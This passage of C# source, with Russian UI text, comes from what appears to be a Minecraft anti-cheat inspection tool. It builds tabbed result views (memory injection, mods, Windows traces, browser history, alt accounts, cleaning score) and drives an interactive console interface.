            Func<string, string, string, string, string, UiRow> addPinned = delegate(string b, string c, string t, string m, string d)
            {
                UiRow ur = new UiRow(); ur.Badge = b; ur.Color = c; ur.Rank = -1; ur.Text = t; ur.Meta = m ?? ""; ur.Detail = d ?? ""; rows.Add(ur);
                return ur;
            };

            if (tabId == "overview")
            {
                foreach (ProcessScanResult lp in r.LiveProcesses)
                {
                    if (lp.UnbackedPeCount > 0)
                        add("инжект", C_RED, "manual-map pe/dll в приватной памяти jvm", "×" + lp.UnbackedPeCount, string.Join(" | ", lp.UnbackedPeDetails.ToArray()));
                    foreach (string dl in lp.SuspiciousDlls)
                    {
                        string dlClean = dl.Replace("[ПОДОЗРИТЕЛЬНЫЙ ПУТЬ DLL] ", "").Trim();
                        string dlName = dlClean;
                        try { if (dlClean.Contains("\\")) dlName = Path.GetFileName(dlClean) + " (temp/подозр. путь)"; } catch { }
                        add("dll", C_RED, dlName, "pid " + lp.Pid, dlClean);
                    }
                    int topRam = Math.Min(lp.RamMatches.Count, 12);
                    for (int i = 0; i < topRam; i++)
                    {
                        RamMatch rm = lp.RamMatches[i];
                        UiRow rRow = add("ram", SeverityToColor(rm.Severity), StripVerbosePrefix(rm.Label), "×" + rm.HitCount, rm.Samples.Count > 0 ? rm.Samples[0] : rm.Pattern);
                        rRow.RamRef = rm;
                    }
                    if (lp.RamMatches.Count > 12)
                        add("ram", C_MUTED, "ещё сигнатуры во вкладке «память»", "+" + (lp.RamMatches.Count - 12), "открой вкладку память сверху");
                }
                foreach (ModReport m in r.Mods)
                {
                    if (m.Verdict == "clean") continue;
                    string col = m.Verdict == "forbidden" ? C_RED : C_AMBER;
                    UiRow mRow = add("мод", col, string.Format("{0} ({1})", m.ModName, m.FileName), m.CheatCount > 0 ? (m.CheatCount + " чит") : "подозр", m.FilePath);
                    mRow.ModRef = m;
                }
                AddGroupedAlerts(r.RunningToolsAlerts, "", false, rows);
                AddGroupedAlerts(r.AntiSsAlerts, "", false, rows);
                AddGroupedAlerts(r.UsnAlerts, "usn", false, rows);
                AddGroupedAlerts(r.ResourcepackAlerts, "пак", false, rows);
                AddGroupedAlerts(r.ConfigAlerts, "конфиг", false, rows);
                AddGroupedAlerts(r.WindowsTraceAlerts, "win", false, rows);
                AddGroupedAlerts(r.LogAlerts, "логи", false, rows);

                // Browser sites are low/green: show real downloads + compact list of sites at the bottom
                List<UiRow> bRows = new List<UiRow>();
                AddGroupedAlerts(r.BrowserDnsAlerts, "браузер", false, bRows);
                SortRowsBySeverity(bRows);
                int greenSites = 0;
                int greenHidden = 0;
                foreach (UiRow br in bRows)
                {
                    if (br.Rank < 2) rows.Add(br);
                    else if (greenSites < 6) { rows.Add(br); greenSites++; }
                    else greenHidden++;
                }
                if (greenHidden > 0)
                    add("браузер", C_GREEN, "ещё сайты во вкладке «браузер»", "+" + greenHidden, "история сайтов и dns-кэш (низкий приоритет)");

                SortRowsBySeverity(rows);
                if (rows.Count == 0) add("чисто", C_GREEN, "запрещённых функций и следов читов не найдено", "ok", "все модули проверки чисты");
            }
            else if (tabId == "ram")
            {
                AddGroupedAlerts(r.RunningToolsAlerts, "", false, rows);
                if (r.LiveProcesses.Count == 0 && rows.Count == 0) add("инфо", C_MUTED, "запущенный процесс minecraft не найден", "", "запусти minecraft перед проверкой для скана jvm ram");
                foreach (ProcessScanResult lp in r.LiveProcesses)
                {
                    addPinned("jvm", C_TEXT, string.Format("{0} (pid {1}) · {2} мб · {3} мс", lp.ProcessName, lp.Pid, lp.ScannedMb, lp.ScanTimeMs), lp.RamMatches.Count + " хитов", "gamedir: " + (lp.DetectedGameDir ?? "—"));
                    foreach (string fl in lp.JvmFlagsAlerts) add("агент", C_RED, fl, "", lp.CommandLine);
                    foreach (string pe in lp.UnbackedPeDetails) add("pe-ram", C_RED, pe, "", "приватная память без файла на диске");
                    foreach (string dl in lp.SuspiciousDlls)
                    {
                        string dlClean = dl.Replace("[ПОДОЗРИТЕЛЬНЫЙ ПУТЬ DLL] ", "").Trim();
                        string dlName = dlClean;
                        try { if (dlClean.Contains("\\")) dlName = Path.GetFileName(dlClean) + " (подозр. путь)"; } catch { }
                        add("dll", C_RED, dlName, "", dlClean);
                    }
                    foreach (RamMatch rm in lp.RamMatches)
                    {
                        UiRow rRow = add(rm.Group.ToLowerInvariant(), SeverityToColor(rm.Severity), StripVerbosePrefix(rm.Label), "×" + rm.HitCount, rm.Samples.Count > 0 ? rm.Samples[0] : rm.Pattern);
                        rRow.RamRef = rm;
                    }
                }
                SortRowsBySeverity(rows);
            }
            else if (tabId == "mods")
            {
                if (r.Mods.Count == 0) add("инфо", C_MUTED, "моды (.jar) не найдены", "", "перетащи .jar на enjoy.bat или выбери папку mods");
                List<ModReport> sortedMods = new List<ModReport>(r.Mods);
                sortedMods.Sort(delegate(ModReport a, ModReport b)
                {
                    int ra = a.Verdict == "forbidden" ? 0 : (a.Verdict == "suspicious" ? 1 : 2);
                    int rb = b.Verdict == "forbidden" ? 0 : (b.Verdict == "suspicious" ? 1 : 2);
                    if (ra != rb) return ra.CompareTo(rb);
                    return b.CheatCount.CompareTo(a.CheatCount);
                });
                foreach (ModReport m in sortedMods)
                {
                    string col = m.Verdict == "forbidden" ? C_RED : (m.Verdict == "suspicious" ? C_AMBER : C_GREEN);
                    UiRow mRow = add(m.Verdict == "forbidden" ? "запр" : (m.Verdict == "suspicious" ? "подозр" : "чисто"), col,
                        string.Format("{0} ({1})", m.ModName, m.FileName),
                        m.CheatCount > 0 ? (m.CheatCount + " чит") : "ok",
                        m.FilePath + (string.IsNullOrEmpty(m.DownloadSource) ? "" : " · скачан: " + m.DownloadSource));
                    mRow.ModRef = m;
                    List<Finding> sortedF = new List<Finding>(m.Findings);
                    sortedF.Sort(delegate(Finding a, Finding b)
                    {
                        int ra = a.Severity == "high" ? 0 : (a.Severity == "medium" ? 1 : 2);
                        int rb = b.Severity == "high" ? 0 : (b.Severity == "medium" ? 1 : 2);
                        return ra.CompareTo(rb);
                    });
                    foreach (Finding fn in sortedF)
                    {
                        string fc = SeverityToColor(fn.Severity);
                        UiRow fRow = add(fn.Category == "cheat" ? "чит" : "возм", fc, "  " + fn.Title, "", fn.Evidence.Count > 0 ? fn.Evidence[0] : fn.Description);
                        fRow.ModRef = m;
                        fRow.FindingRef = fn;
                    }
                }
            }
            else if (tabId == "windows")
            {
                AddGroupedAlerts(r.UsnAlerts, "usn", false, rows);
                AddGroupedAlerts(r.WindowsTraceAlerts, "", false, rows);
                foreach (UsbDeviceInfo u in r.UsbDevices) add("usb", C_GREEN, u.Name, "", "serial: " + u.Serial);
                SortRowsBySeverity(rows);
                if (rows.Count == 0) add("чисто", C_GREEN, "следов в bam, pcasvc, shimcache, shellbags, корзине и usn нет", "ok", "");
            }
            else if (tabId == "browser")
            {
                AddGroupedAlerts(r.BrowserDnsAlerts, "браузер", false, rows);
                AddGroupedAlerts(r.ResourcepackAlerts, "пак", false, rows);
                AddGroupedAlerts(r.ConfigAlerts, "конфиг", false, rows);
                AddGroupedAlerts(r.LogAlerts, "логи", false, rows);
                SortRowsBySeverity(rows);
                if (rows.Count == 0) add("чисто", C_GREEN, "в браузерах, dns, ресурспаках, конфигах и логах чисто", "ok", "");
            }
            else if (tabId == "timeline")
            {
                if (r.Timeline.Count == 0) add("инфо", C_MUTED, "событий хронологии не собрано", "", "");
                foreach (TimelineEvent te in r.Timeline)
                {
                    string tc = SeverityToColor(te.Severity);
                    string shortTs = te.Timestamp.Length >= 16 ? te.Timestamp.Substring(5, 11) : te.Timestamp;
                    add(te.Source.ToLowerInvariant(), tc, te.Action, shortTs, te.Target);
                }
            }
            else if (tabId == "alts")
            {
                if (r.AltAccounts.Count == 0) add("инфо", C_MUTED, "аккаунты в лаунчерах не обнаружены", "", "");
                foreach (AltAccount al in r.AltAccounts) add("ник", C_WHITE, al.Username, al.Source.ToLowerInvariant(), "обновлён: " + al.LastSeen);
            }
            else if (tabId == "antiss")
            {
                string scCol = r.CleaningScore >= 50 ? C_RED : (r.CleaningScore >= 20 ? C_AMBER : C_GREEN);
                addPinned("очистка", scCol, "индекс зачистки пк", r.CleaningScore + "%", r.CleaningReasons.Count > 0 ? string.Join(" · ", r.CleaningReasons.ToArray()) : "признаков преднамеренной очистки нет");
                AddGroupedAlerts(r.AntiSsAlerts, "", false, rows);
                SortRowsBySeverity(rows);
            }
            return rows;
        }

        public static void PrintStaticSummary(FullSsReport r)
        {
            InitAnsi();
            int w = SafeWidth();
            int colW = Math.Min(82, Math.Max(56, w - 6));
            int pad = Math.Max(0, (w - colW) / 2);
            StringBuilder sb = new StringBuilder(2048);

            sb.Append("\n");
            string vCol = r.OverallVerdict == "forbidden" ? C_RED : (r.OverallVerdict == "suspicious" ? C_AMBER : C_GREEN);
            string vTxt = r.OverallVerdict == "forbidden" ? "запрещено" : (r.OverallVerdict == "suspicious" ? "подозрительно" : "чисто");
            int gap = Math.Max(1, colW - 5 - vTxt.Length);
            sb.Append(' ', pad).Append(Col(BOLD + C_WHITE, "enjoy")).Append(' ', gap).Append(Col(BOLD + vCol, vTxt)).Append("\n");
            sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\n");

            List<UiRow> rows = BuildTabRows(r, r.Mode == "static" ? "mods" : "overview");
            int lim = Math.Min(rows.Count, 22);
            for (int i = 0; i < lim; i++)
            {
                UiRow ur = rows[i];
                bool hasBar = (ur.Color == C_RED || ur.Color == C_AMBER || ur.Color == C_GREEN);
                string bFit = Fit(ur.Badge, 8);
                string meta = CleanOneLine(ur.Meta);
                if (meta.Length > 14) meta = meta.Substring(0, 13) + "…";
                int metaW = meta.Length > 0 ? meta.Length + 2 : 0;
                int txtW = Math.Max(10, colW - 12 - metaW);
                sb.Append(' ', pad);
                sb.Append(hasBar ? Col(ur.Color, "▎ ") : "  ");
                sb.Append(Col(ur.Color, bFit)).Append("  ").Append(Col(C_TEXT, Fit(ur.Text, txtW)));
                if (metaW > 0) sb.Append("  ").Append(Col(C_DIM, meta));
                sb.Append("\n");
            }
            if (rows.Count > lim)
                sb.Append(' ', pad).Append(Col(C_DIM, string.Format("… и ещё {0}", rows.Count - lim))).Append("\n");

            sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\n");
            sb.Append(' ', pad)
              .Append(Col(r.TotalHighAlerts > 0 ? C_RED : C_DIM, "▎ крит " + r.TotalHighAlerts))
              .Append(Col(C_DIM, "  ·  "))
              .Append(Col(r.TotalMediumAlerts > 0 ? C_AMBER : C_DIM, "▎ средн " + r.TotalMediumAlerts))
              .Append(Col(C_DIM, string.Format("  ·  моды {0}/{1}  ·  очистка {2}%  ·  {3:F2}с", r.ForbiddenMods, r.TotalMods, r.CleaningScore, r.TotalTimeMs / 1000.0)))
              .Append("\n\n");
            Console.Write(sb.ToString());
        }

        // Zero-Flicker Frameless Swiss-Monochrome Results TUI (No Dots, No Cage Boxes, Exact Height Fit)
        public static string ShowInteractiveResults(FullSsReport r)
        {
            if (!IsInteractiveTty())
            {
                PrintStaticSummary(r);
                return "exit";
            }
            InitAnsi();

            string[,] tabs = new string[,]
            {
                { "overview", "сводка" },
                { "ram",      "память" },
                { "mods",     "моды" },
                { "windows",  "windows" },
                { "browser",  "браузер" },
                { "timeline", "таймлайн" },
                { "alts",     "альты" },
                { "antiss",   "анти-ss" }
            };
            int tabCount = tabs.GetLength(0);
            int activeTab = (r.Mode == "static") ? 2 : ((r.Mode == "ram") ? 1 : 0);
            int scroll = 0;
            int selectedRow = 0;
            string hoverId = "";
            string copyNotice = "";

            IntPtr hIn = GetStdHandle(STD_INPUT_HANDLE);
            uint origInMode = 0;
            bool hasInMode = GetConsoleMode(hIn, out origInMode);
            if (hasInMode)
            {
                uint newMode = (origInMode & ~ENABLE_QUICK_EDIT_MODE) | ENABLE_EXTENDED_FLAGS | ENABLE_MOUSE_INPUT | ENABLE_WINDOW_INPUT;
                SetConsoleMode(hIn, newMode);
            }

            try
            {
                bool prevLeft = false;
                bool needRedraw = true;
                List<HitBox> boxes = new List<HitBox>();
                List<UiRow> rows = BuildTabRows(r, tabs[activeTab, 0]);
                int pageSize = 10;

                while (true)
                {
                    if (needRedraw)
                    {
                        needRedraw = false;
                        int w = SafeWidth();
                        int h = SafeHeight();
                        int colW = Math.Min(92, Math.Max(60, w - 6));
                        int pad = Math.Max(0, (w - colW) / 2);

                        boxes = new List<HitBox>();
                        rows = BuildTabRows(r, tabs[activeTab, 0]);
                        if (selectedRow >= rows.Count) selectedRow = Math.Max(0, rows.Count - 1);
                        // Exact vertical budget: 1 top + 1 hdr + 1 tabs + 1 rule + 1 gap + pageSize + 1 gap + 1 rule + 2 detail + 1 footer = pageSize + 10 <= h - 1
                        pageSize = Math.Max(4, h - 11);
                        if (scroll > Math.Max(0, rows.Count - pageSize)) scroll = Math.Max(0, rows.Count - pageSize);

                        StringBuilder sb = new StringBuilder(6144);
                        sb.Append("\x1b[?25l\x1b[H");
                        int curRow = 0;
                        sb.Append("\x1b[K\n"); curRow++;

                        // Row 1: Header (enjoy left, calm lowercase verdict right — NO bullet dot!)
                        string vCol = r.OverallVerdict == "forbidden" ? C_RED : (r.OverallVerdict == "suspicious" ? C_AMBER : C_GREEN);
                        string vTxt = r.OverallVerdict == "forbidden" ? "запрещено" : (r.OverallVerdict == "suspicious" ? "подозрительно" : "чисто");
                        int hGap = Math.Max(1, colW - 5 - vTxt.Length);
                        sb.Append(' ', pad).Append(Col(BOLD + C_WHITE, "enjoy")).Append(' ', hGap).Append(Col(BOLD + vCol, vTxt)).Append("\x1b[K\n"); curRow++;

                        // Row 2: Clickable Tabs with quiet dim counts + Row 3: Hairline rule with white ━ underline under active tab!
                        int tabRow = curRow;
                        List<string> tabNames = new List<string>();
                        List<string> tabCnts = new List<string>();
                        int totalTabLen = 0;
                        int tabSep = 3;
                        for (int i = 0; i < tabCount; i++)
                        {
                            int cnt = CountTabItems(r, tabs[i, 0]);
                            string nm = tabs[i, 1];
                            string ct = (cnt > 0 && i > 0 && i < 6) ? (" " + cnt) : "";
                            tabNames.Add(nm);
                            tabCnts.Add(ct);
                            totalTabLen += nm.Length + ct.Length + (i < tabCount - 1 ? tabSep : 0);
                        }
                        if (totalTabLen > colW)
                        {
                            tabSep = 2;
                            totalTabLen = 0;
                            for (int i = 0; i < tabCount; i++)
                                totalTabLen += tabNames[i].Length + tabCnts[i].Length + (i < tabCount - 1 ? tabSep : 0);
                        }
                        if (totalTabLen > colW)
                        {
                            tabSep = 1;
                            totalTabLen = 0;
                            for (int i = 0; i < tabCount; i++) { tabCnts[i] = ""; totalTabLen += tabNames[i].Length + (i < tabCount - 1 ? 1 : 0); }
                        }

                        sb.Append(' ', pad);
                        int curX = pad;
                        int activeStartOff = 0, activeLen = 0;
                        for (int i = 0; i < tabCount; i++)
                        {
                            string nm = tabNames[i];
                            string ct = tabCnts[i];
                            int fullLen = nm.Length + ct.Length;
                            string tid = "tab:" + i;
                            boxes.Add(new HitBox { Row = tabRow, X1 = curX, X2 = curX + fullLen - 1, Id = tid });
                            if (i == activeTab)
                            {
                                activeStartOff = curX - pad;
                                activeLen = fullLen;
                                sb.Append(BOLD + C_WHITE).Append(nm).Append(RST);
                                if (ct.Length > 0) sb.Append(C_MUTED).Append(ct).Append(RST);
                            }
                            else if (hoverId == tid)
                            {
                                sb.Append(C_WHITE).Append(nm).Append(RST);
                                if (ct.Length > 0) sb.Append(C_MUTED).Append(ct).Append(RST);
                            }
                            else
                            {
                                sb.Append(C_MUTED).Append(nm).Append(RST);
                                if (ct.Length > 0) sb.Append(C_DIM).Append(ct).Append(RST);
                            }
                            if (i < tabCount - 1) { sb.Append(' ', tabSep); curX += fullLen + tabSep; }
                            else curX += fullLen;
                        }
                        sb.Append("\x1b[K\n"); curRow++;

                        // Row 3: Single hairline rule with crisp white ━ underline right below active tab
                        sb.Append(' ', pad);
                        for (int i = 0; i < colW; i++)
                            sb.Append((i >= activeStartOff && i < activeStartOff + activeLen) ? Col(C_WHITE, "━") : Col(C_LINE, "─"));
                        sb.Append("\x1b[K\n"); curRow++;

                        sb.Append("\x1b[K\n"); curRow++;

                        // Scrollbar geometry
                        int thumbPos = 0, thumbLen = pageSize;
                        if (rows.Count > pageSize)
                        {
                            thumbLen = Math.Max(1, (pageSize * pageSize) / rows.Count);
                            thumbPos = (scroll * (pageSize - thumbLen)) / Math.Max(1, rows.Count - pageSize);
                        }

                        // Rows: zero bullet dots! Clean cursor + muted category tag + crisp text + quiet right meta + thin scrollbar
                        int endIdx = Math.Min(rows.Count, scroll + pageSize);
                        for (int k = 0; k < pageSize; k++)
                        {
                            int idx = scroll + k;
                            string scrollChar = (rows.Count <= pageSize) ? " " : ((k >= thumbPos && k < thumbPos + thumbLen) ? Col(C_MUTED, "┃") : Col(C_LINE, "│"));

                            if (idx < endIdx)
                            {
                                UiRow ur = rows[idx];
                                string rid = "row:" + idx;
                                bool isSel = (idx == selectedRow);
                                bool isHov = (hoverId == rid);
                                boxes.Add(new HitBox { Row = curRow, X1 = pad, X2 = pad + colW - 3, Id = rid });

                                bool hasBar = (ur.Color == C_RED || ur.Color == C_AMBER || ur.Color == C_GREEN);
                                string bFit = Fit(ur.Badge, 8);
                                string meta = CleanOneLine(ur.Meta);
                                if (meta.Length > 14) meta = meta.Substring(0, 13) + "…";
                                int metaW = meta.Length > 0 ? meta.Length + 2 : 0;
                                // 2 (cursor) + 2 (severity bar) + 8 (badge) + 2 (gap) + txtW + metaW + 2 (gap+scroll) == colW
                                int txtW = Math.Max(10, colW - 16 - metaW);
                                string txtFit = Fit(ur.Text, txtW);
                                string bg = isSel ? BG_SEL : (isHov ? BG_HOV : "");

                                sb.Append(' ', pad);
                                if (!string.IsNullOrEmpty(bg)) sb.Append(bg);
                                sb.Append(isSel ? (C_WHITE + "▸ ") : "  ");
                                sb.Append(hasBar ? (ur.Color + "▎ ") : "  ");
                                sb.Append(ur.Color).Append(bFit).Append("  ");
                                sb.Append(isSel ? (BOLD + C_WHITE) : C_TEXT).Append(txtFit);
                                if (metaW > 0) sb.Append(C_DIM).Append("  ").Append(meta);
                                sb.Append(" ").Append(RST).Append(scrollChar).Append("\x1b[K\n");
                            }
                            else
                            {
                                sb.Append(' ', pad + colW - 1).Append(scrollChar).Append("\x1b[K\n");
                            }
                            curRow++;
                        }

                        sb.Append("\x1b[K\n"); curRow++;
                        sb.Append(' ', pad).Append(Col(C_LINE, new string('─', colW))).Append("\x1b[K\n"); curRow++;

                        // 2-line Detail Inspector
                        string det = !string.IsNullOrEmpty(copyNotice)
                            ? copyNotice
                            : ((rows.Count > 0 && selectedRow < rows.Count && !string.IsNullOrEmpty(rows[selectedRow].Detail))
                                ? rows[selectedRow].Detail
                                : "enter или повторный клик по строке — открыть полный код/контекст");
                        det = CleanOneLine(det);
                        string dLine1 = det.Length > colW ? det.Substring(0, colW) : det.PadRight(colW);
                        string dLine2 = det.Length > colW ? Fit(det.Substring(colW), colW) : new string(' ', colW);
                        sb.Append(' ', pad).Append(Col(!string.IsNullOrEmpty(copyNotice) ? C_GREEN : C_MUTED, dLine1)).Append("\x1b[K\n"); curRow++;
                        sb.Append(' ', pad).Append(Col(C_DIM, dLine2)).Append("\x1b[K\n"); curRow++;

                        // Bottom Status + Clickable Footer (guaranteed inside viewport!)
                        int footRow = curRow;
                        string posStr = string.Format("{0}/{1}", rows.Count == 0 ? 0 : (selectedRow + 1), rows.Count);
                        string pCrit = "▎ крит " + r.TotalHighAlerts;
                        string pMed = "▎ средн " + r.TotalMediumAlerts;
                        string pTail = string.Format(" · очистка {0}% · {1:F1}с", r.CleaningScore, r.TotalTimeMs / 1000.0);
                        string bInspect = "[enter] код";
                        string bCopy = "[c] копия";
                        string bMenu = "[m] меню";
                        string bExit = "[esc]";
                        int rightW = posStr.Length + 2 + bInspect.Length + 2 + bCopy.Length + 2 + bMenu.Length + 2 + bExit.Length;
                        int leftLen = pCrit.Length + 3 + pMed.Length + pTail.Length;
                        bool compactLeft = (leftLen + rightW + 2 > colW);
                        if (compactLeft)
                        {
                            pTail = string.Format(" · {0}%", r.CleaningScore);
                            leftLen = pCrit.Length + 2 + pMed.Length + pTail.Length;
                        }
                        if (leftLen + rightW + 2 > colW)
                        {
                            pTail = "";
                            bInspect = "[↵] код";
                            bCopy = "[c]";
                            bMenu = "[m]";
                            rightW = posStr.Length + 2 + bInspect.Length + 2 + bCopy.Length + 2 + bMenu.Length + 2 + bExit.Length;
                            leftLen = pCrit.Length + 2 + pMed.Length;
                        }
                        int fGap = Math.Max(1, colW - leftLen - rightW);

                        sb.Append(' ', pad)
                          .Append(Col(r.TotalHighAlerts > 0 ? C_RED : C_DIM, pCrit))
                          .Append(Col(C_DIM, compactLeft ? "  " : " · "))
                          .Append(Col(r.TotalMediumAlerts > 0 ? C_AMBER : C_DIM, pMed))
                          .Append(Col(C_DIM, pTail))
                          .Append(' ', fGap);
                        int cx = pad + leftLen + fGap;
                        sb.Append(Col(C_DIM, posStr)).Append("  ");
                        cx += posStr.Length + 2;

                        boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bInspect.Length - 1, Id = "act:inspect" });
                        sb.Append(Col(hoverId == "act:inspect" ? (BOLD + C_WHITE) : C_TEXT, bInspect)).Append("  ");
                        cx += bInspect.Length + 2;

                        boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bCopy.Length - 1, Id = "act:copy" });
                        sb.Append(Col(hoverId == "act:copy" ? C_WHITE : C_MUTED, bCopy)).Append("  ");
                        cx += bCopy.Length + 2;

                        boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bMenu.Length - 1, Id = "act:menu" });
                        sb.Append(Col(hoverId == "act:menu" ? C_WHITE : C_MUTED, bMenu)).Append("  ");
                        cx += bMenu.Length + 2;

                        boxes.Add(new HitBox { Row = footRow, X1 = cx, X2 = cx + bExit.Length - 1, Id = "act:exit" });
                        sb.Append(Col(hoverId == "act:exit" ? C_WHITE : C_DIM, bExit));
                        sb.Append("\x1b[K\x1b[J");

                        Console.Write(sb.ToString());
                        copyNotice = "";
                    }

                    INPUT_RECORD[] recs = new INPUT_RECORD[1];
                    uint readCount;
                    if (!ReadConsoleInput(hIn, recs, 1, out readCount) || readCount == 0) continue;
                    INPUT_RECORD rec = recs[0];

                    if (rec.EventType == 0x0004) { needRedraw = true; continue; }

                    if (rec.EventType == 0x0001 && rec.KeyEvent.bKeyDown != 0)
                    {
                        ushort vk = rec.KeyEvent.wVirtualKeyCode;
                        char ch = char.ToLowerInvariant(rec.KeyEvent.UnicodeChar);
                        if (vk == 27 || ch == 'q') return "exit";
                        if (ch == 'm') return "menu";
                        if (ch == 'c') { copyNotice = CopySummaryToClipboard(r) ? "сводка скопирована в буфер обмена" : "не удалось скопировать"; needRedraw = true; continue; }
                        if ((vk == 13 || vk == 32 || ch == 'e') && rows.Count > 0 && selectedRow >= 0 && selectedRow < rows.Count)
                        {
                            prevLeft = ShowRowInspector(rows[selectedRow], hIn, false);
                            needRedraw = true;
                            continue;
                        }
                        if (vk == 37) { activeTab = (activeTab - 1 + tabCount) % tabCount; scroll = 0; selectedRow = 0; needRedraw = true; continue; }
                        if (vk == 39 || vk == 9) { activeTab = (activeTab + 1) % tabCount; scroll = 0; selectedRow = 0; needRedraw = true; continue; }
                        if (vk == 38 && selectedRow > 0) { selectedRow--; if (selectedRow < scroll) scroll = selectedRow; needRedraw = true; continue; }
                        if (vk == 40 && selectedRow + 1 < rows.Count) { selectedRow++; if (selectedRow >= scroll + pageSize) scroll = selectedRow - pageSize + 1; needRedraw = true; continue; }
                        if (vk == 33 && rows.Count > 0) { selectedRow = Math.Max(0, selectedRow - pageSize); scroll = Math.Max(0, scroll - pageSize); needRedraw = true; continue; }
                        if (vk == 34 && rows.Count > 0) { selectedRow = Math.Min(rows.Count - 1, selectedRow + pageSize); scroll = Math.Min(Math.Max(0, rows.Count - pageSize), scroll + pageSize); needRedraw = true; continue; }
                        if (ch >= '1' && ch <= '8') { activeTab = ch - '1'; scroll = 0; selectedRow = 0; needRedraw = true; continue; }
                    }
                    else if (rec.EventType == 0x0002)
                    {
                        if (rec.MouseEvent.dwEventFlags == 0x0004)
                        {
                            short delta = (short)((rec.MouseEvent.dwButtonState >> 16) & 0xFFFF);
                            int oldScroll = scroll, oldSel = selectedRow;
                            if (delta > 0 && scroll > 0) { scroll = Math.Max(0, scroll - 3); selectedRow = Math.Max(0, selectedRow - 3); }
                            else if (delta < 0 && scroll + pageSize < rows.Count) { scroll = Math.Min(rows.Count - pageSize, scroll + 3); selectedRow = Math.Min(rows.Count - 1, selectedRow + 3); }
                            if (scroll != oldScroll || selectedRow != oldSel) needRedraw = true;
                            continue;
                        }

                        int mx = rec.MouseEvent.dwMousePosition.X;
                        int my = rec.MouseEvent.dwMousePosition.Y;
                        string newHover = "";
                        for (int i = 0; i < boxes.Count; i++)
                        {
                            if (my == boxes[i].Row && mx >= boxes[i].X1 && mx <= boxes[i].X2) { newHover = boxes[i].Id; break; }
                        }
                        if (newHover != hoverId) { hoverId = newHover; needRedraw = true; }

                        bool leftNow = (rec.MouseEvent.dwButtonState & 0x0001) != 0;
                        if (leftNow && !prevLeft && rec.MouseEvent.dwEventFlags == 0 && !string.IsNullOrEmpty(newHover))
                        {
                            if (newHover.StartsWith("tab:")) { activeTab = int.Parse(newHover.Substring(4)); scroll = 0; selectedRow = 0; needRedraw = true; }
                            else if (newHover.StartsWith("row:"))
                            {
                                int clickedIdx = int.Parse(newHover.Substring(4));
                                if (clickedIdx == selectedRow && clickedIdx >= 0 && clickedIdx < rows.Count)
                                {
                                    prevLeft = ShowRowInspector(rows[selectedRow], hIn, true);
                                    needRedraw = true;
                                    continue;
                                }
                                selectedRow = clickedIdx;
                                needRedraw = true;
                            }
                            else if (newHover == "act:inspect")
                            {
                                if (rows.Count > 0 && selectedRow >= 0 && selectedRow < rows.Count)
                                {
                                    prevLeft = ShowRowInspector(rows[selectedRow], hIn, true);
                                    needRedraw = true;
                                    continue;
                                }
                            }
                            else if (newHover == "act:copy") { copyNotice = CopySummaryToClipboard(r) ? "сводка скопирована в буфер обмена" : "не удалось скопировать"; needRedraw = true; }
                            else if (newHover == "act:menu") return "menu";
                            else if (newHover == "act:exit") return "exit";
                        }
                        prevLeft = leftNow;
                    }
                }
            }
            finally
            {
                if (hasInMode) SetConsoleMode(hIn, origInMode);
                try { Console.Write("\x1b[?25h"); } catch { }
            }
        }

        private class InspectorLine
        {
            public string Text;
            public string Color;
            public int HlStart; // -1 if none
            public int HlEnd;
            public string HlColor;
        }

        public static List<string> ReadTextFileContext(string path, string needleHint, int radius)
        {
            List<string> result = new List<string>();
            if (string.IsNullOrEmpty(path)) return result;
            try
            {
                if (!File.Exists(path)) return result;
                string ext = Path.GetExtension(path).ToLowerInvariant();
                bool isText = (ext == ".log" || ext == ".txt" || ext == ".properties" || ext == ".json" ||
                               ext == ".ahk" || ext == ".py" || ext == ".cfg" || ext == ".ini" ||
                               ext == ".toml" || ext == ".bat" || ext == ".cmd" || ext == ".ps1" ||
                               ext == ".yml" || ext == ".yaml" || ext == ".mcmeta" || ext == ".xml");
                if (!isText) return result;
                FileInfo fi = new FileInfo(path);
                if (fi.Length == 0 || fi.Length > 4 * 1024 * 1024) return result;

                List<string> allLines = new List<string>();
                using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                using (StreamReader sr = new StreamReader(fs, Encoding.UTF8, true))
                {
                    string ln;
                    while ((ln = sr.ReadLine()) != null && allLines.Count < 50000)
                        allLines.Add(ln);
                }
                if (allLines.Count == 0) return result;

                // Extract useful candidate tokens from needleHint
                List<string> needles = new List<string>();
                if (!string.IsNullOrEmpty(needleHint))
                {
                    string[] parts = needleHint.Split(new char[] { '|', '·', '\r', '\n', '"', '\'' }, StringSplitOptions.RemoveEmptyEntries);
                    for (int i = 0; i < parts.Length; i++)
                    {
                        string t = parts[i].Trim();
                        if (t.StartsWith("строка:", StringComparison.OrdinalIgnoreCase)) t = t.Substring(7).Trim();
                        if (t.Length >= 4 && t.Length <= 120) needles.Add(t);
                    }
                    string[] words = needleHint.Split(new char[] { ' ', ':', ',', ';', '(', ')', '[', ']', '/', '\\', '=', '\t' }, StringSplitOptions.RemoveEmptyEntries);
                    for (int i = 0; i < words.Length; i++)
                    {
                        string w = words[i].Trim();
                        if (w.Length >= 5 && w.Length <= 64 && !needles.Contains(w)) needles.Add(w);
                    }
                }

                int hitIdx = -1;
                for (int ni = 0; ni < needles.Count && hitIdx < 0; ni++)
                {
                    string nd = needles[ni];
                    for (int i = 0; i < allLines.Count; i++)
                    {
                        if (allLines[i].IndexOf(nd, StringComparison.OrdinalIgnoreCase) >= 0) { hitIdx = i; break; }
                    }
                }

                if (hitIdx >= 0)
                {
                    int from = Math.Max(0, hitIdx - radius);
                    int to = Math.Min(allLines.Count - 1, hitIdx + radius);
                    for (int ci = from; ci <= to; ci++)
                        result.Add(string.Format("{0} {1,5} │ {2}", ci == hitIdx ? ">>" : "  ", ci + 1, allLines[ci]));
                }
                else
                {
                    int lim = Math.Min(allLines.Count, 40);
                    for (int ci = 0; ci < lim; ci++)
                        result.Add(string.Format("   {0,5} │ {1}", ci + 1, allLines[ci]));
                    if (allLines.Count > lim)
                        result.Add(string.Format("   … ещё {0} строк в файле", allLines.Count - lim));
                }
            }
            catch { }
            return result;
        }

        private static List<InspectorLine> BuildInspectorContent(UiRow ur, out string plainCopy)
        {
            List<InspectorLine> lines = new List<InspectorLine>();
            StringBuilder cp = new StringBuilder(4096);
            string accent = (ur.Color == C_RED || ur.Color == C_AMBER || ur.Color == C_GREEN) ? ur.Color : C_WHITE;

